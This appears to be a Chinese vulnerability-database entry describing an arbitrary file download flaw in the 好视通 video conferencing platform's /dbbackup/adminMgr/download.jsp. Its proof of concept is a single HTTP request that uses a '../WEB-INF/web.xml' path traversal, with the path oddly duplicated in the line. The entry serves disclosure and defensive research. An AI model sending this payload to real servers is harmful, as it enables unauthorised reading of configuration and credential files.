---
title: 好视通视频会议平台 /dbbackup/adminMgr/download.jsp 路径存在任意文件下载
cve: ''
severity: 中危
type: 文件读取
vendor: ''
product: 好视通视频会议平台
published: '2024-02-26'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/1fd34e41-eccd-4928-bc05-6e791e431d5d
biupoc_url: https://poc.biu.life/ti/IlxWRtrR6y3rbeimElsapa3eJJjpfoswhaQebAZg_5sG11B2jb3MYi5o4sxdH7bj1TLUkTf4QkJYkaEfX7D7PcdSnK820Ly2xH6KSVyfluEz9bxsRVrpreWce3o158TM6iEGUdCZMK1Th31U5Qs9IS0UbLrn
references: []
---

# 好视通视频会议平台 /dbbackup/adminMgr/download.jsp 路径存在任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IlxWRtrR6y3rbeimElsapa3eJJjpfoswhaQebAZg_5sG11B2jb3MYi5o4sxdH7bj1TLUkTf4QkJYkaEfX7D7PcdSnK820Ly2xH6KSVyfluEz9bxsRVrpreWce3o158TM6iEGUdCZMK1Th31U5Qs9IS0UbLrn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取
- **影响产品**：好视通视频会议平台
- **收录日期**：2024-02-26
- **PoC 状态**：Public

## 描述

/

## PoC

```http
GET /dbbackup/adminMgr/download.jsp?fileName=../WEB-INF/web.xml/dbbackup/adminMgr/download.jsp?fileName=../WEB-INF/web.xml HTTP/1.1
```

独立文件：[`pocs/2024/2024_好视通视频会议平台-dbbackup-adminmgr-download-jsp-路径存在任意文件下载.http`](../../pocs/2024/2024_好视通视频会议平台-dbbackup-adminmgr-download-jsp-路径存在任意文件下载.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/1fd34e41-eccd-4928-bc05-6e791e431d5d
- 无
